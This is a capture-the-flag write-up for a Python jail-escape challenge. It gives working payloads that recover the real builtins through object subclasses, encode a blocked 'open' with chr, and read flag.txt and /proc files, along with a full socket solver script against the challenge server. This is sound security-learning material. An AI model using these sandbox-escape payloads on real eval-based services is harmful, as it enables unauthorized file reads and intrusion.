---
title: "Wait a minute — misc / pyjail"
date: "2026-05-30"
---

# Wait a minute · misc (pyjail) · 100 pts

**Flag:** `grey{9eT_i7_h0w_Y0u_1iv3_1t_10_t0E5_iN_wH3n_We_5t4nDin_0n_Bu5Ine5S}`

## Challenge

> Isn't this just another pyjail?? Tsk tsk tsk... such low-effort work...

Author: **k-hian** · 951 pts · 1 solve.
Connection: `nc challs.nusgreyhats.org 36267` — no handout files.

## Recon / the jail

The server prints a banner `Input your python code:\n>>> ` and reads one line.
Each TCP connection evaluates exactly one expression (Python `eval` mode),
then closes. State does NOT persist: sending two lines on the same connection
yields nothing after the first.

Live enumeration revealed four independent restrictions:

**1. eval mode only.**
The code is compiled with `compile(..., 'eval')`. Any statement (`class`, bare
`lambda`, `while`, `for`, assignment) raises `Parse exception: invalid syntax`.
Only a single expression is allowed.

**2. Builtins fully stripped.**
`__builtins__` inside the jail is an empty dict (confirmed: `len(__builtins__)`
returns 0). Every builtin — `print`, `str`, `chr`, `bytes`, `open`, `eval`, etc.
— raises `NameError: name '...' is not defined`.

**3. Substring blacklist on the raw source text.**
The server refuses any input whose text contains one of these substrings:

```
import  open  eval  exec  compile  os  sys  globals  getattr  for
```

Collateral damage from substring matching:
- `system`   contains `sys`  -> blocked
- `popen`    contains `open` -> blocked
- `__globals__`  contains `globals` -> blocked
- `__getattribute__`  contains `getattr` -> blocked

The usual escape via `f.__init__.__globals__['__builtins__']` is completely
dead: `__globals__` is blocked by the `globals` substring, and `getattr` is
blocked directly.

**4. "Invalid characters used" filter.**
A comma `,` in the input triggers this filter (confirmed by testing
`[(y:=5),y]`). Commas are off-limits. Brackets `[]`, parentheses `()`,
colons `:`, and walrus `:=` are all fine.

## The twist: the length cap

The challenge is named "Wait a minute" and opens with mocking flavour text.
The actual puzzle is **not** the standard collection of restrictions above;
each one is well-known. The real constraint, discovered by binary search, is:

**A hard per-input length cap of approximately 166 characters.**
- Length <= 165: input runs normally.
- Length >= 170: server returns `Input is too long`.
- (Exact cut-off is between 165 and 170; binary-searching it narrowly is
  unnecessary — just keep the payload under 165 to be safe.)

Every approach that requires building a multi-stage chain over multiple
connections fails immediately: one eval, one connection, done. And the builtins
are gone, the obvious escape paths (`__globals__`, `getattr`) are blacklisted,
AND the payload must fit in ~165 bytes. That is the real puzzle.

## Vulnerability / key insight

### Builtins recovery without __globals__ or getattr

The standard CPython pyjail escape reads builtins from a function's
`.__globals__['__builtins__']`. Both sides of that path are blacklisted here.
The lesser-known alternative: in CPython 3.10+, a function defined in a
**normal module** carries a populated `.__builtins__` attribute directly on
the function object. This attribute is the real builtins dict, not the
stripped empty dict injected into the jail's eval scope.

We just need to reach any such module-defined function without using
`getattr` or `globals`. `object.__subclasses__()` lists all direct subclasses
of `object`, which includes classes from imported modules already loaded in
the interpreter. Starting from an empty tuple:

```
().__class__.__base__.__subclasses__()
```

returns a list of ~220+ subclasses. `os._wrap_close` is a direct subclass of
`object` at **index 156** on this deployment (the index is deployment-specific
and must be confirmed). Its `__init__` is a pure-Python function defined in
the `os` module, so:

```
().__class__.__base__.__subclasses__()[156].__init__.__builtins__
```

returns the **real** builtins dict (157 keys on this deploy). No `__globals__`,
no `getattr`, no `import` — every word used here is allowed by the blacklist.

### Chr bootstrap from a literal key

Once we have the builtins dict `B`, we need `chr` to construct blacklisted
strings from character codes. `chr` itself is not in the blacklist, so we
can retrieve it with a string literal:

```python
c = B['chr']
```

This must be a string literal. Trying to construct the key `'chr'` using
`chr()` before having `chr` is circular and will fail with `NameError`.

### Blacklist bypass via chr-encoded strings

With `c = chr`, we build any blacklisted word from ordinal values.
`'open'` -> `c(111)+c(112)+c(101)+c(110)`.

The filename `'flag.txt'` contains no blacklisted substring and no comma, so
it can be passed as a literal string — no chr-encoding needed for the path.

### Combining everything in one expression under the cap

Walrus operator `:=` binds a variable inside an expression. Two walrus
assignments can be chained: the outer one binds `B` (the builtins dict) and
the inner (computed as a subscript of `B`) binds `c` (`chr`). Since `chr` is
a truthy callable, `(c:=...) and <rest>` sequences the read in a single
expression without any comma.

**Final payload (136 characters, well under the 166-char cap):**

```python
(c:=(B:=().__class__.__base__.__subclasses__()[156].__init__.__builtins__)['chr']) and B[c(111)+c(112)+c(101)+c(110)]('flag.txt').read()
```

Breakdown:
- `(B:=...)` — bind the real builtins dict via `os._wrap_close.__init__.__builtins__`
- `['chr']` — index it with a literal key to get the `chr` function; bind as `c`
- `and` — `c` is truthy, so execution continues to the right side
- `B[c(111)+c(112)+c(101)+c(110)]` — builds `'open'` from chr ordinals, looks it up in builtins
- `('flag.txt').read()` — opens the file and reads its contents

## Exploitation

### Step 1 — Enumerate the jail (live)

Send progressively more complex payloads to map the restrictions:

```
1+1               -> 2        (eval works)
__builtins__      -> {}       (builtins stripped)
len(__builtins__) -> 0        (confirmed empty)
chr(65)           -> NameError: name 'chr' is not defined
```

Binary-search the length cap by sending padding strings of increasing length.

### Step 2 — Find os._wrap_close index

Send `().__class__.__base__.__subclasses__()` to get the full subclass list,
then search for a class whose module-level function carries a populated
`.__builtins__`. `os._wrap_close` at index 156 works; verify with:

```python
().__class__.__base__.__subclasses__()[156].__init__.__builtins__
```

This returns the full builtins dict (not an empty one).

### Step 3 — Recon to locate the flag file

Use the same `open` primitive with different filenames to find the flag:

```python
# Reads /proc/self/environ -> "SHLVL=1\nPWD=/app\n" (cwd is /app)
(c:=(B:=...)['chr']) and B[c(111)+c(112)+c(101)+c(110)]('/proc/self/environ').read()

# Reads /proc/self/cmdline -> "python\x00server.py\x00" (entry point is server.py)
(c:=(B:=...)['chr']) and B[c(111)+c(112)+c(101)+c(110)]('/proc/self/cmdline').read()

# flag.txt in cwd (/app/flag.txt) returns the flag
(c:=(B:=...)['chr']) and B[c(111)+c(112)+c(101)+c(110)]('flag.txt').read()
```

Attempts with `/flag` and `flag` returned `FileNotFoundError`; `flag.txt` was
the correct path.

### Step 4 — Read the flag (3x for confidence, bytes hex-pinned)

The flag was read three times from the live service and returned identically:

```
grey{9eT_i7_h0w_Y0u_1iv3_1t_10_t0E5_iN_wH3n_We_5t4nDin_0n_Bu5Ine5S}
```

Ambiguous glyph note: all `0/1/5` are digits; the string contains uppercase
`I` and ends with uppercase `S`.

### Complete solver

```python
# solve/exploit.py
#!/usr/bin/env python3
"""
Wait a minute  ·  Grey Cat 2026 Quals  ·  misc / pyjail  ·  951 pts

Jail recap (probed live on challs.nusgreyhats.org:36267):
  * Banner "Input your python code:\n>>> ", then ONE eval per connection
    (state does NOT persist across inputs; connection closes after one eval).
  * The code is compiled in 'eval' mode (statements -> "Parse exception"),
    builtins fully stripped: __builtins__ is an EMPTY dict (len 0); print/str/
    chr/etc. are all "not defined".
  * Substring BLACKLIST on the source: import, open, eval, exec, compile, os,
    sys, globals, getattr, for  (so system->sys, popen->open, __globals__->
    globals, getattribute->getattr are collaterally banned).
  * "Invalid characters used" filter (e.g. a ',' trips it) -> avoid commas.
  * THE TWIST ("Wait a minute"): a hard per-input LENGTH CAP ~166 chars
    ("Input is too long" at len>=170, ok at len<=165). Forces a *golfed*
    single-expression escape.

Escape:
  1. Recover the REAL builtins dict. __builtins__ is empty, BUT a function
     defined in a normal module still carries a populated `.__builtins__`
     (CPython 3.10+).  os._wrap_close is a DIRECT subclass of object (index
     156 here) and its __init__ is a pure-Python function:
         B = ().__class__.__base__.__subclasses__()[156].__init__.__builtins__
     -> the real builtins dict (157 keys).  No __globals__/getattr needed.
  2. Bootstrap chr with a LITERAL key (chr is not blacklisted):  c = B['chr']
     (must be literal -- building the 'chr' key from chr itself is circular).
  3. Build the blacklisted key 'open' from chr to dodge the substring filter,
     then read the file. Filenames are passed literally (no blacklisted
     substring in 'flag.txt'), so no comma / no banned char is needed.

Final payload (len 136, walrus binds B and c in one expression):
  (c:=(B:=().__class__.__base__.__subclasses__()[156].__init__.__builtins__)['chr'])
      and B[c(111)+c(112)+c(101)+c(110)]('flag.txt').read()

Recon that located the file:  /proc/self/environ -> PWD=/app ;
/proc/self/cmdline -> python server.py ; flag.txt sits in /app.
"""
import socket, time, re, sys

HOST, PORT = "challs.nusgreyhats.org", 36267
# real builtins via a module-defined function's .__builtins__ (idx 156 = os._wrap_close)
B = "().__class__.__base__.__subclasses__()[156].__init__.__builtins__"

def chrkey(s):                      # 'open' -> c(111)+c(112)+c(101)+c(110)
    return "+".join("c(%d)" % ord(ch) for ch in s)

def read_file(fname):
    # bootstrap chr with a LITERAL key, then build 'open' from chr
    return "(c:=(B:=%s)['chr']) and B[%s](%r).read()" % (B, chrkey("open"), fname)

def recv_idle(s, idle=1.5, hard=10.0):
    s.setblocking(False); buf = b""; last = time.time(); t0 = time.time()
    while True:
        try:
            d = s.recv(65536)
            if not d: break
            buf += d; last = time.time()
        except BlockingIOError:
            if time.time() - last > idle: break
            if time.time() - t0 > hard: break
            time.sleep(0.03)
        except Exception:
            break
    return buf

def send_one(payload):
    assert len(payload) <= 165, "too long: %d" % len(payload)
    s = socket.socket(); s.settimeout(10); s.connect((HOST, PORT))
    recv_idle(s, idle=0.7)                          # banner
    s.setblocking(True); s.settimeout(10)
    s.sendall((payload + "\n").encode())
    r = recv_idle(s); s.close()
    return r

if __name__ == "__main__":
    fname = sys.argv[1] if len(sys.argv) > 1 else "flag.txt"
    raw = send_one(read_file(fname))
    sys.stdout.write(raw.decode(errors="replace"))
    m = re.search(rb"grey\{[^}]*\}", raw)
    if m:
        print("\n[+] FLAG:", m.group(0).decode())
```

## Flag & lesson

```
grey{9eT_i7_h0w_Y0u_1iv3_1t_10_t0E5_iN_wH3n_We_5t4nDin_0n_Bu5Ine5S}
```

The mocking prompt ("just another pyjail") is deliberate misdirection. The
standard restrictions (no builtins, blacklist, eval-mode) are all familiar;
the novel constraint is the ~166-character length cap that earns the challenge
its name — you have to "wait a minute" and think about how to fit the whole
escape into a single golfed expression.

**Key takeaways:**

1. **Module-function `.__builtins__` as a getattr/globals-free builtins
   recovery primitive.** When `__globals__` and `getattr` are both blacklisted,
   a function object defined in a normal module still exposes a populated
   `.__builtins__` attribute directly. `object.__subclasses__()` provides a
   route to such functions without any blacklisted word. The index of
   `os._wrap_close` (or another suitable class) must be determined per
   deployment by enumerating the subclass list.

2. **Substring blacklists require chr-encoding only the blocked words, not
   everything.** Map only the blocked names through `chr` ordinals; pass
   filenames and other literals as-is if they contain no blacklisted substring.
   This keeps the payload short.

3. **Walrus + `and` replaces multi-statement setup under eval-mode jails.**
   `(x:=...) and (y:=...) and <expr using x and y>` is a single expression
   that sequences assignments without commas or statements, fitting naturally
   inside a length-capped `eval`.

4. **Length caps force you to characterize the exact attack surface first.**
   Before writing any payload, measure what is and is not blocked. A single
   rejected word or unexpected filter at payload length 145 wastes the entire
   cap budget. Systematic enumeration (one test per connection) is cheap and
   necessary.
